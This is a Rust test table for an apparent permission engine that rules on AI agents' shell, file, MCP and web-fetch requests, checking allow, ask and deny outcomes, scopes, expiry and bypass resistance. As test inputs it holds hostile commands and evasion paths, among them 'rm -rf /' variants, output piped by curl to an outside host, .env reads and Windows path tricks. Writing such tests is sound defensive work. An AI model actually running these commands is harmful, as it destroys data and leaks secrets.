//! The tool rule table: rules + request → action and the rule it rests on, including
//! conflicts of scopes, attempts to allow outward actions and known ways around patterns.

use navak_outbox::{
    Action, ArgPattern, Context, Decision, Lang, McpCall, McpRuleSet, PolicyError, PolicySet,
    Reason, RememberError, Request, RuleSet, Scope, Shell, Source, Subject, ToolHints, decide,
    remember,
};
use serde_json::{Map, Value, json};

use Action::{Allow as A, Ask as Q, Deny as D};

const PROJECT: &str = "C:/Projects/app";
const NOW: i64 = 1_800_000_000; // 2027-01-15

/// A request in the table.
#[derive(Clone, Copy)]
enum R {
    /// `bash` command run by the `Bash` tool.
    Sh(&'static str),
    /// PowerShell command run by the `PowerShell` tool.
    Ps(&'static str),
    /// `cmd.exe` command run by `shell`.
    Cmd(&'static str),
    /// A path tool.
    Path(&'static str, &'static str),
    /// MCP: server, tool, arguments as JSON.
    Mcp(&'static str, &'static str, &'static str),
    /// Another tool with arguments as JSON.
    Tool(&'static str, &'static str),
}

/// Who asks.
#[derive(Clone, Copy)]
enum C {
    Default,
    Agent(&'static str),
    Session(&'static str),
    Now(i64),
    NoProject,
}

/// No rules at all, not even the built-in ones. A rule text with `!` in front: the owner's
/// rules without the built-in ones.
const EMPTY: &str = "EMPTY";

const ALLOW_STATUS: &str =
    "[[rule]]\nid = 'a-status'\naction = 'allow'\ntool = 'Bash'\ncommand = 'git status'\n";
const ALLOW_GIT: &str =
    "[[rule]]\nid = 'a-git'\naction = 'allow'\ntool = 'Bash'\ncommand = 'git'\n";
const ALLOW_PUSH: &str =
    "[[rule]]\nid = 'a-push'\naction = 'allow'\ntool = 'Bash'\ncommand = 'git push'\n";
const DENY_PUSH: &str = "[[rule]]\nid = 'd-push'\naction = 'deny'\ntool = 'Bash'\ncommand = 'git push'\nmatch = ['git -C . push']\nnot_match = ['git status']\n";
const DENY_RM: &str = "[[rule]]\nid = 'd-rm'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm -rf'\nmatch = ['rm -fr /', \"bash -c 'rm -rf x'\"]\nnot_match = ['rm x']\n";
const ALLOW_RM: &str = "[[rule]]\nid = 'a-rm'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\n";
const ALLOW_CARGO_TEST: &str =
    "[[rule]]\nid = 'a-test'\naction = 'allow'\ntool = 'Bash'\ncommand = 'cargo test'\n";
const EXACT_CARGO_TEST: &str = "[[rule]]\nid = 'a-test-exact'\naction = 'allow'\ntool = 'Bash'\ncommand = 'cargo test'\nexact = true\n";
const EXACT_CARGO: &str = "[[rule]]
id = 'a-cargo-exact'
action = 'allow'
tool = 'Bash'
command = 'cargo'
exact = true
";
const ASK_CARGO: &str =
    "[[rule]]\nid = 'q-cargo'\naction = 'ask'\ntool = 'Bash'\ncommand = 'cargo'\n";
const DENY_BASH: &str = "[[rule]]\nid = 'd-bash'\naction = 'deny'\ntool = 'Bash'\n";
const ALLOW_BASH: &str = "[[rule]]\nid = 'a-bash'\naction = 'allow'\ntool = 'Bash'\n";

const DENY_RM_ALL_ALLOW_SESSION: &str = "[[rule]]\nid = 'd-rm-all'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'a-rm-s1'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { session = 's1' }\n";
const DENY_RM_PROJECT_ALLOW_SESSION: &str = "[[rule]]\nid = 'a-rm-s1'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { session = 's1' }\n\n[[rule]]\nid = 'd-rm-p'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\nscope = { project = 'C:/Projects/app' }\n";
const ALLOW_RM_CODEX: &str = "[[rule]]\nid = 'a-rm-codex'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { agent = 'Codex' }\n";
const ALLOW_RM_PROJECT_SPELLED: &str = "[[rule]]\nid = 'a-rm-p'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { project = 'c:\\\\projects\\\\APP\\\\' }\n";
const ALLOW_RM_OTHER_PROJECT: &str = "[[rule]]\nid = 'a-rm-o'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { project = 'C:/Projects/other' }\n";
const ALLOW_RM_S2: &str = "[[rule]]\nid = 'a-rm-s2'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nscope = { session = 's2' }\n";
const DENY_RM_S1_ALLOW_ALL: &str = "[[rule]]\nid = 'a-rm'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'd-rm-s1'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\nscope = { session = 's1' }\n";
const DENY_RM_S2_ALLOW_ALL: &str = "[[rule]]\nid = 'a-rm'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'd-rm-s2'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\nscope = { session = 's2' }\n";
const ASK_RM_CLAUDE_ALLOW_ALL: &str = "[[rule]]\nid = 'a-rm'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'q-rm-claude'\naction = 'ask'\ntool = 'Bash'\ncommand = 'rm'\nscope = { agent = 'claude' }\n";
const ALLOW_RM_EXPIRED: &str = "[[rule]]\nid = 'a-rm-old'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nexpires = 2020-01-01T00:00:00Z\n";
const ALLOW_RM_LATER: &str = "[[rule]]\nid = 'a-rm-later'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\nexpires = 2030-01-01T00:00:00+04:00\n";
const DENY_RM_EXPIRED_ALLOW: &str = "[[rule]]\nid = 'a-rm'\naction = 'allow'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'd-rm-old'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\nexpires = 2020-01-01T00:00:00Z\n";

const DENY_CLASS_PUSH: &str = "[[rule]]\nid = 'd-class-push'\naction = 'deny'\nclass = 'git_push'\nmatch = ['git -C . push']\nnot_match = ['git status']\n";
const DENY_OUTWARD: &str = "[[rule]]\nid = 'd-outward'\naction = 'deny'\nclass = 'outward'\n";
const ALLOW_SAFE: &str = "[[rule]]\nid = 'a-safe'\naction = 'allow'\nclass = 'safe'\nmatch = ['ls -la']\nnot_match = ['git push']\n";
const DENY_UNKNOWN: &str = "[[rule]]\nid = 'd-unknown'\naction = 'deny'\nclass = 'unknown'\n";
const ASK_DEPLOY: &str = "[[rule]]\nid = 'q-deploy'\naction = 'ask'\nclass = 'deploy'\n";

const ALLOW_EDIT_SRC: &str = "[[rule]]\nid = 'a-src'\naction = 'allow'\ntool = 'Edit'\npath = 'src/**'\nmatch = ['src/a/b.rs', 'SRC\\\\x.rs']\nnot_match = ['src/../x.rs', 'Cargo.toml']\n";
const DENY_ENV: &str = "[[rule]]\nid = 'd-env'\naction = 'deny'\ntool = 'Read'\npath = '**/.env'\nmatch = ['.env', 'a/.env']\nnot_match = ['.envrc']\n";
const DENY_WINDOWS: &str =
    "[[rule]]\nid = 'd-win'\naction = 'deny'\ntool = 'Write'\npath = 'C:\\\\Windows\\\\**'\n";

const ALLOW_TG_GET: &str = "[[rule]]\nid = 'a-tg-get'\naction = 'allow'\nmcp = 'telegram/get_*'\nmatch = [{ server = 'telegram', tool = 'getHistory' }]\nnot_match = [{ server = 'telegram', tool = 'send_message' }]\n";
const DENY_TG_42: &str = "[[rule]]\nid = 'd-tg-42'\naction = 'deny'\nmcp = 'telegram/send_message'\nargs = { chat_id = '42' }\nmatch = [{ server = 'telegram', tool = 'send_message', args = { chat_id = 42 } }]\nnot_match = [{ server = 'telegram', tool = 'send_message', args = { chat_id = 7 } }]\n";
const ALLOW_DOCS: &str = "[[rule]]\nid = 'a-docs'\naction = 'allow'\ntool = 'WebFetch'\nargs = { url = 'https://docs.rs/*' }\nmatch = [{ args = { url = 'https://docs.rs/serde' } }]\nnot_match = [{ args = { url = 'https://evil.io/' } }]\n";

type Row = (&'static str, R, C, Action, Option<&'static str>);

fn rows() -> Vec<Row> {
    let deny_push_allow_git: &'static str =
        Box::leak(format!("{DENY_PUSH}\n{ALLOW_GIT}").into_boxed_str());
    let allow_deny_rm: &'static str = Box::leak(format!("{ALLOW_RM}\n{DENY_RM}").into_boxed_str());
    let ask_allow_cargo: &'static str =
        Box::leak(format!("{ALLOW_CARGO_TEST}\n{ASK_CARGO}").into_boxed_str());
    let deny_bash_allow_status: &'static str =
        Box::leak(format!("{ALLOW_STATUS}\n{DENY_BASH}").into_boxed_str());
    let safe_deploy: &'static str =
        Box::leak(format!("{ALLOW_SAFE}\n{ASK_DEPLOY}").into_boxed_str());
    let no_builtin = |s: &str| -> &'static str { Box::leak(format!("!{s}").into_boxed_str()) };
    use C::Default as X;
    vec![
        // empty set and built-in rules alone
        (EMPTY, R::Sh("git status"), X, Q, None),
        (EMPTY, R::Sh("git push"), X, Q, None),
        (EMPTY, R::Path("Read", "src/a.rs"), X, Q, None),
        ("", R::Sh("git push"), X, Q, Some("outward-ask")),
        ("", R::Sh("ls"), X, Q, None),
        ("", R::Path("Read", "src/a.rs"), X, Q, None),
        (
            "",
            R::Mcp("gmail", "send_email", "{}"),
            X,
            Q,
            Some("outward-ask"),
        ),
        // allow by command words
        (ALLOW_STATUS, R::Sh("git status"), X, A, Some("a-status")),
        (
            ALLOW_STATUS,
            R::Sh("git status --short"),
            X,
            A,
            Some("a-status"),
        ),
        (
            ALLOW_STATUS,
            R::Sh("git -C . status"),
            X,
            A,
            Some("a-status"),
        ),
        (
            ALLOW_STATUS,
            R::Sh("bash -c 'git status'"),
            X,
            A,
            Some("a-status"),
        ),
        (
            ALLOW_STATUS,
            R::Sh("git status && git push"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (ALLOW_STATUS, R::Sh("git status; rm -rf /"), X, Q, None),
        (ALLOW_STATUS, R::Sh("git stash"), X, Q, None),
        (ALLOW_STATUS, R::Sh("git $CMD"), X, Q, None),
        (ALLOW_STATUS, R::Sh("git STATUS"), X, Q, None),
        // deny by command words, and the ways around a text match
        (DENY_PUSH, R::Sh("git push"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("git -C . push"), X, D, Some("d-push")),
        (
            DENY_PUSH,
            R::Sh("git -c x=y push origin main"),
            X,
            D,
            Some("d-push"),
        ),
        (
            DENY_PUSH,
            R::Sh("bash -lc 'git push'"),
            X,
            D,
            Some("d-push"),
        ),
        (
            DENY_PUSH,
            R::Sh("cd x && git push --force"),
            X,
            D,
            Some("d-push"),
        ),
        (DENY_PUSH, R::Ps("git push"), X, D, Some("d-push")),
        (DENY_PUSH, R::Cmd("cmd /c git push"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("GIT.EXE PUSH"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("git --weird push"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("git $X push"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("echo $(git push)"), X, D, Some("d-push")),
        (DENY_PUSH, R::Sh("git status"), X, Q, None),
        (deny_push_allow_git, R::Sh("git push"), X, D, Some("d-push")),
        (deny_push_allow_git, R::Sh("git log"), X, A, Some("a-git")),
        // outward actions are never allowed
        (ALLOW_GIT, R::Sh("git push"), X, Q, Some("outward-ask")),
        (
            no_builtin(ALLOW_GIT),
            R::Sh("git push"),
            X,
            Q,
            Some("a-git"),
        ),
        (
            no_builtin(ALLOW_PUSH),
            R::Sh("git push"),
            X,
            Q,
            Some("a-push"),
        ),
        (
            no_builtin(ALLOW_PUSH),
            R::Sh("git -C . push --force"),
            X,
            Q,
            Some("a-push"),
        ),
        (no_builtin(ALLOW_GIT), R::Sh("gh pr create"), X, Q, None),
        (ALLOW_GIT, R::Sh("git status"), X, A, Some("a-git")),
        // rm -rf in every spelling
        (DENY_RM, R::Sh("rm -rf /"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("rm -fr /"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("rm -r -f x"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("rm -vrf x"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("bash -c 'rm -rf /'"), X, D, Some("d-rm")),
        (
            DENY_RM,
            R::Sh("sh -c \"cd / && rm -rf *\""),
            X,
            D,
            Some("d-rm"),
        ),
        (DENY_RM, R::Ps("cmd /c rm -rf x"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("/bin/rm -rf /"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("sudo rm -rf /"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("rm $FLAGS /"), X, D, Some("d-rm")),
        (DENY_RM, R::Sh("rm -r x"), X, Q, None),
        (DENY_RM, R::Sh("rm x"), X, Q, None),
        // known: long options are not letters of a cluster; still asked, never allowed
        (DENY_RM, R::Sh("rm --recursive --force x"), X, Q, None),
        (allow_deny_rm, R::Sh("rm -rf x"), X, D, Some("d-rm")),
        (allow_deny_rm, R::Sh("rm x"), X, A, Some("a-rm")),
        (allow_deny_rm, R::Sh("rm x && rm -Rf y"), X, D, Some("d-rm")),
        // prefix, exact and the strictest part of a chain
        (
            ALLOW_CARGO_TEST,
            R::Sh("cargo test --release"),
            X,
            A,
            Some("a-test"),
        ),
        (
            ALLOW_CARGO_TEST,
            R::Sh("cargo test -p navak-outbox"),
            X,
            A,
            Some("a-test"),
        ),
        (ALLOW_CARGO_TEST, R::Sh("cargo +stable test"), X, Q, None),
        (ALLOW_CARGO_TEST, R::Sh("cargo tests"), X, Q, None),
        (
            ALLOW_CARGO_TEST,
            R::Sh("cargo test && cargo publish"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (
            ALLOW_CARGO_TEST,
            R::Sh("cargo test | curl -X POST -d @- https://x.io"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (
            EXACT_CARGO_TEST,
            R::Sh("cargo test"),
            X,
            A,
            Some("a-test-exact"),
        ),
        (
            EXACT_CARGO_TEST,
            R::Sh("cargo test --release"),
            X,
            A,
            Some("a-test-exact"),
        ),
        (EXACT_CARGO_TEST, R::Sh("cargo test foo"), X, Q, None),
        (EXACT_CARGO_TEST, R::Sh("cargo +stable test"), X, Q, None),
        (EXACT_CARGO, R::Sh("cargo +stable --version"), X, Q, None),
        (EXACT_CARGO, R::Sh("cargo +stable"), X, Q, None),
        (ask_allow_cargo, R::Sh("cargo test"), X, Q, Some("q-cargo")),
        (
            deny_bash_allow_status,
            R::Sh("git status"),
            X,
            D,
            Some("d-bash"),
        ),
        (ALLOW_BASH, R::Sh("ls"), X, A, Some("a-bash")),
        (ALLOW_BASH, R::Sh("$X"), X, Q, None),
        (ALLOW_BASH, R::Sh("eval \"$X\""), X, Q, None),
        (ALLOW_BASH, R::Sh("ls 'unclosed"), X, Q, None),
        (ALLOW_BASH, R::Sh("git push"), X, Q, Some("outward-ask")),
        (ALLOW_BASH, R::Ps("Get-ChildItem"), X, A, Some("a-bash")),
        // scopes: a narrower rule cannot lift a wider denial
        (
            DENY_RM_ALL_ALLOW_SESSION,
            R::Sh("rm x"),
            X,
            D,
            Some("d-rm-all"),
        ),
        (
            DENY_RM_PROJECT_ALLOW_SESSION,
            R::Sh("rm x"),
            X,
            D,
            Some("d-rm-p"),
        ),
        (
            DENY_RM_PROJECT_ALLOW_SESSION,
            R::Sh("rm x"),
            C::NoProject,
            A,
            Some("a-rm-s1"),
        ),
        (ALLOW_RM_CODEX, R::Sh("rm x"), X, Q, None),
        (
            ALLOW_RM_CODEX,
            R::Sh("rm x"),
            C::Agent("codex"),
            A,
            Some("a-rm-codex"),
        ),
        (
            ALLOW_RM_PROJECT_SPELLED,
            R::Sh("rm x"),
            X,
            A,
            Some("a-rm-p"),
        ),
        (ALLOW_RM_OTHER_PROJECT, R::Sh("rm x"), X, Q, None),
        (ALLOW_RM_S2, R::Sh("rm x"), X, Q, None),
        (
            ALLOW_RM_S2,
            R::Sh("rm x"),
            C::Session("s2"),
            A,
            Some("a-rm-s2"),
        ),
        (DENY_RM_S1_ALLOW_ALL, R::Sh("rm x"), X, D, Some("d-rm-s1")),
        (DENY_RM_S2_ALLOW_ALL, R::Sh("rm x"), X, A, Some("a-rm")),
        (
            DENY_RM_S2_ALLOW_ALL,
            R::Sh("rm x"),
            C::Session("s2"),
            D,
            Some("d-rm-s2"),
        ),
        (
            ASK_RM_CLAUDE_ALLOW_ALL,
            R::Sh("rm x"),
            X,
            Q,
            Some("q-rm-claude"),
        ),
        (
            ASK_RM_CLAUDE_ALLOW_ALL,
            R::Sh("rm x"),
            C::Agent("codex"),
            A,
            Some("a-rm"),
        ),
        // expiry
        (ALLOW_RM_EXPIRED, R::Sh("rm x"), X, Q, None),
        (
            ALLOW_RM_EXPIRED,
            R::Sh("rm x"),
            C::Now(1_500_000_000),
            A,
            Some("a-rm-old"),
        ),
        (ALLOW_RM_LATER, R::Sh("rm x"), X, A, Some("a-rm-later")),
        (
            ALLOW_RM_LATER,
            R::Sh("rm x"),
            C::Now(1_893_441_600),
            Q,
            None,
        ),
        (DENY_RM_EXPIRED_ALLOW, R::Sh("rm x"), X, A, Some("a-rm")),
        // classes
        (
            DENY_CLASS_PUSH,
            R::Sh("git push"),
            X,
            D,
            Some("d-class-push"),
        ),
        (
            DENY_CLASS_PUSH,
            R::Sh("bash -c 'git -C repo push'"),
            X,
            D,
            Some("d-class-push"),
        ),
        (
            DENY_CLASS_PUSH,
            R::Sh("gh pr create"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (
            DENY_OUTWARD,
            R::Mcp("gmail", "send_email", "{}"),
            X,
            D,
            Some("d-outward"),
        ),
        (DENY_OUTWARD, R::Sh("ls"), X, Q, None),
        (ALLOW_SAFE, R::Sh("ls -la"), X, A, Some("a-safe")),
        (ALLOW_SAFE, R::Sh("git push"), X, Q, Some("outward-ask")),
        (ALLOW_SAFE, R::Sh("./build.sh"), X, Q, None),
        (ALLOW_SAFE, R::Sh("ls && ./x.sh"), X, Q, None),
        (DENY_UNKNOWN, R::Sh("eval \"$X\""), X, D, Some("d-unknown")),
        (DENY_UNKNOWN, R::Sh("ls"), X, Q, None),
        (
            safe_deploy,
            R::Sh("vercel --prod"),
            X,
            Q,
            Some("outward-ask"),
        ),
        // paths: normalization, `..`, case, UNC and `\\?\`
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", "src/main.rs"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", r"C:\Projects\app\src\main.rs"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", r"SRC\Main.RS"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", "src/../../other/x.rs"),
            X,
            Q,
            None,
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", "src/../Cargo.toml"),
            X,
            Q,
            None,
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", r"\\?\C:\Projects\app\src\a.rs"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", r"\\server\share\src\a.rs"),
            X,
            Q,
            None,
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", r"\\.\C:\Projects\app\src\a.rs"),
            X,
            Q,
            None,
        ),
        (ALLOW_EDIT_SRC, R::Path("Edit", "c:src/a.rs"), X, Q, None),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", "src/a.rs"),
            C::NoProject,
            Q,
            None,
        ),
        (ALLOW_EDIT_SRC, R::Path("Write", "src/a.rs"), X, Q, None),
        (
            ALLOW_EDIT_SRC,
            R::Path("MultiEdit", "src/a.rs"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("apply_patch", "src/a.rs"),
            X,
            A,
            Some("a-src"),
        ),
        (
            ALLOW_EDIT_SRC,
            R::Path("Edit", "C:/Projects/app-other/src/a.rs"),
            X,
            Q,
            None,
        ),
        (DENY_ENV, R::Path("Read", ".env"), X, D, Some("d-env")),
        (
            DENY_ENV,
            R::Path("Read", r"config\.ENV"),
            X,
            D,
            Some("d-env"),
        ),
        (DENY_ENV, R::Path("Read", ".env. "), X, D, Some("d-env")),
        (
            DENY_ENV,
            R::Path("Read", ".env::$DATA"),
            X,
            D,
            Some("d-env"),
        ),
        (
            DENY_ENV,
            R::Path("Read", r"\\.\pipe\x"),
            X,
            D,
            Some("d-env"),
        ),
        (
            DENY_ENV,
            R::Path("Read", ".env"),
            C::NoProject,
            D,
            Some("d-env"),
        ),
        (DENY_ENV, R::Path("Read", r"C:\Other\.env"), X, Q, None),
        (
            DENY_WINDOWS,
            R::Path("Write", r"c:\windows\system32\x.dll"),
            X,
            D,
            Some("d-win"),
        ),
        (
            DENY_WINDOWS,
            R::Path("Write", r"\\?\C:\WINDOWS\x"),
            X,
            D,
            Some("d-win"),
        ),
        (
            DENY_WINDOWS,
            R::Path("Write", r"C:\Projects\..\Windows\x"),
            X,
            D,
            Some("d-win"),
        ),
        (
            DENY_WINDOWS,
            R::Path("Write", r"..\..\Windows\x"),
            X,
            D,
            Some("d-win"),
        ),
        (
            DENY_WINDOWS,
            R::Path("Write", "x"),
            C::NoProject,
            D,
            Some("d-win"),
        ),
        (DENY_WINDOWS, R::Path("Write", r"C:\Windowsx\a"), X, Q, None),
        // MCP tools and their arguments
        (
            ALLOW_TG_GET,
            R::Mcp("telegram", "get_history", "{}"),
            X,
            A,
            Some("a-tg-get"),
        ),
        (
            ALLOW_TG_GET,
            R::Mcp("telegram", "mcp__telegram__get_chats", "{}"),
            X,
            A,
            Some("a-tg-get"),
        ),
        (
            ALLOW_TG_GET,
            R::Mcp("telegram", "send_message", "{\"chat_id\": 1}"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (
            ALLOW_TG_GET,
            R::Mcp("slack", "get_history", "{}"),
            X,
            Q,
            None,
        ),
        (
            DENY_TG_42,
            R::Mcp("telegram", "send_message", "{\"chat_id\": 42}"),
            X,
            D,
            Some("d-tg-42"),
        ),
        (
            DENY_TG_42,
            R::Mcp("telegram", "send_message", "{\"chat_id\": \"42\"}"),
            X,
            D,
            Some("d-tg-42"),
        ),
        (
            DENY_TG_42,
            R::Mcp("Telegram", "sendMessage", "{\"chatId\": 42}"),
            X,
            D,
            Some("d-tg-42"),
        ),
        (
            DENY_TG_42,
            R::Mcp("telegram", "send_message", "{\"chat_id\": 7}"),
            X,
            Q,
            Some("outward-ask"),
        ),
        (
            DENY_TG_42,
            R::Mcp("telegram", "send_message", "{}"),
            X,
            Q,
            Some("outward-ask"),
        ),
        // other tools by argument fields
        (
            ALLOW_DOCS,
            R::Tool("WebFetch", "{\"url\": \"https://docs.rs/serde\"}"),
            X,
            A,
            Some("a-docs"),
        ),
        (
            ALLOW_DOCS,
            R::Tool("web_fetch", "{\"url\": \"https://docs.rs/tokio\"}"),
            X,
            A,
            Some("a-docs"),
        ),
        (
            ALLOW_DOCS,
            R::Tool(
                "WebFetch",
                "{\"url\": \"https://evil.io/?https://docs.rs/\"}",
            ),
            X,
            Q,
            None,
        ),
        (
            ALLOW_DOCS,
            R::Tool("WebFetch", "{\"url\": \"HTTPS://DOCS.RS/x\"}"),
            X,
            Q,
            None,
        ),
        (ALLOW_DOCS, R::Tool("WebFetch", "{}"), X, Q, None),
    ]
}

fn classifiers() -> (RuleSet, McpRuleSet) {
    match (RuleSet::builtin(), McpRuleSet::builtin()) {
        (Ok(c), Ok(m)) => (c, m),
        _ => panic!("built-in classifier rules load"),
    }
}

fn set(rules: &str, commands: &RuleSet, mcp: &McpRuleSet) -> PolicySet {
    if rules == EMPTY {
        return PolicySet::empty();
    }
    let (base, text) = match rules.strip_prefix('!') {
        Some(text) => (PolicySet::empty(), text),
        None => match PolicySet::builtin() {
            Ok(b) => (b, rules),
            Err(e) => panic!("built-in tool rules load: {e}"),
        },
    };
    match base.with_toml(&format!("version = 1\n{text}"), commands, mcp) {
        Ok(s) => s,
        Err(e) => panic!("rules load: {e}\n{text}"),
    }
}

fn args(json: &str) -> Map<String, Value> {
    match serde_json::from_str::<Value>(json) {
        Ok(Value::Object(m)) => m,
        _ => panic!("arguments are a JSON object"),
    }
}

fn run(rules: &PolicySet, request: R, who: C, commands: &RuleSet, mcp: &McpRuleSet) -> Decision {
    let mut context = Context {
        agent: "claude",
        project: Some(PROJECT),
        session: Some("s1"),
        now: NOW,
    };
    match who {
        C::Default => {}
        C::Agent(a) => context.agent = a,
        C::Session(s) => context.session = Some(s),
        C::Now(t) => context.now = t,
        C::NoProject => context.project = None,
    }
    let command = |tool: &'static str, text: &str, shell: Shell| {
        let verdict = commands.classify(text, shell);
        decide(
            &Request {
                context,
                subject: Subject::Command {
                    tool,
                    verdict: &verdict,
                },
            },
            rules,
        )
    };
    match request {
        R::Sh(text) => command("Bash", text, Shell::Posix),
        R::Ps(text) => command("PowerShell", text, Shell::PowerShell),
        R::Cmd(text) => command("shell", text, Shell::Cmd),
        R::Path(tool, path) => decide(
            &Request {
                context,
                subject: Subject::Path { tool, path },
            },
            rules,
        ),
        R::Mcp(server, tool, json) => {
            let arguments = args(json);
            let call = McpCall {
                server,
                tool,
                arguments: Some(&arguments),
                hints: ToolHints::default(),
            };
            let verdict = mcp.classify(&call);
            decide(
                &Request {
                    context,
                    subject: Subject::Mcp {
                        call,
                        class: verdict.class(),
                    },
                },
                rules,
            )
        }
        R::Tool(tool, json) => {
            let arguments = args(json);
            decide(
                &Request {
                    context,
                    subject: Subject::Tool {
                        tool,
                        arguments: Some(&arguments),
                        class: None,
                    },
                },
                rules,
            )
        }
    }
}

fn describe(r: R) -> String {
    match r {
        R::Sh(t) | R::Ps(t) | R::Cmd(t) => t.to_owned(),
        R::Path(tool, p) => format!("{tool} {p}"),
        R::Mcp(s, t, a) => format!("{s}/{t} {a}"),
        R::Tool(t, a) => format!("{t} {a}"),
    }
}

#[test]
fn table() {
    let (commands, mcp) = classifiers();
    let rows = rows();
    assert!(rows.len() >= 80, "the table has {} rows", rows.len());
    let mut failures = Vec::new();
    for (rules, request, who, action, rule) in rows {
        let policy = set(rules, &commands, &mcp);
        let decision = run(&policy, request, who, &commands, &mcp);
        let got_rule = decision.rule.as_ref().map(|r| r.id.as_str());
        if decision.action != action || got_rule != rule {
            failures.push(format!(
                "{}: expected {action:?} {rule:?}, got {:?} {got_rule:?} ({:?})",
                describe(request),
                decision.action,
                decision.reason
            ));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn allowed_outward_action_is_asked_with_a_reason() {
    let (commands, mcp) = classifiers();
    let policy = set(&format!("!{ALLOW_PUSH}"), &commands, &mcp);
    let decision = run(&policy, R::Sh("git push"), C::Default, &commands, &mcp);
    assert_eq!(decision.action, Q);
    assert!(matches!(decision.reason, Reason::Outward(ref c) if c.name() == "git_push"));
    let ru = decision.explain(Lang::Ru);
    let en = decision.explain(Lang::En);
    assert!(
        ru.contains("«a-push»") && ru.contains("«Исходящих»"),
        "{ru}"
    );
    assert!(en.contains("a-push") && en.contains("Outbox"), "{en}");
}

#[test]
fn explanations_name_rule_source_and_scope() {
    let (commands, mcp) = classifiers();
    let policy = set(DENY_RM_S1_ALLOW_ALL, &commands, &mcp);
    let decision = run(&policy, R::Sh("rm x"), C::Default, &commands, &mcp);
    assert_eq!(
        decision.explain(Lang::Ru),
        "Запрещено по правилу «d-rm-s1» (владельца, в сессии s1)."
    );
    assert_eq!(
        decision.explain(Lang::En),
        "Denied by rule “d-rm-s1” (owner's, in session s1)."
    );
    let none = run(
        &PolicySet::empty(),
        R::Sh("ls"),
        C::Default,
        &commands,
        &mcp,
    );
    assert_eq!(none.explain(Lang::En), "Ask: no rule applies.");
    let unknown = run(
        &PolicySet::empty(),
        R::Sh("$X"),
        C::Default,
        &commands,
        &mcp,
    );
    assert_eq!(unknown.reason, Reason::Unknown);
    assert!(
        unknown
            .explain(Lang::Ru)
            .starts_with("Спросить: действие не удалось")
    );
    let builtin = set("", &commands, &mcp);
    let push = run(&builtin, R::Sh("git push"), C::Default, &commands, &mcp);
    assert!(push.explain(Lang::Ru).contains("встроенное"));
    assert!(push.explain(Lang::En).contains("Outbox"));
}

#[test]
fn compound_command_names_the_deciding_part() {
    let (commands, mcp) = classifiers();
    let policy = set(&format!("{ALLOW_STATUS}\n{DENY_RM}"), &commands, &mcp);
    let decision = run(
        &policy,
        R::Sh("git status && rm -rf / && ls"),
        C::Default,
        &commands,
        &mcp,
    );
    assert_eq!(decision.action, D);
    assert_eq!(decision.part, Some(1));
}

fn load_err(text: &str) -> PolicyError {
    let (commands, mcp) = classifiers();
    match PolicySet::empty().with_toml(text, &commands, &mcp) {
        Ok(_) => panic!("the file must be refused:\n{text}"),
        Err(e) => e,
    }
}

#[test]
fn files_that_break_the_format_are_refused_whole() {
    let invalid = |text: &str| {
        let e = load_err(&format!("version = 1\n{text}"));
        assert!(matches!(e, PolicyError::Invalid { .. }), "{e}: {text}");
    };
    invalid("[[rule]]\nid = 'x'\naction = 'allow'\nclass = 'git_push'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'allow'\nclass = 'outward'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'allow'\nclass = 'unknown'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'allow'\nclass = 'my_crm'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'maybe'\ntool = 'Bash'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\nclass = 'safe'\n");
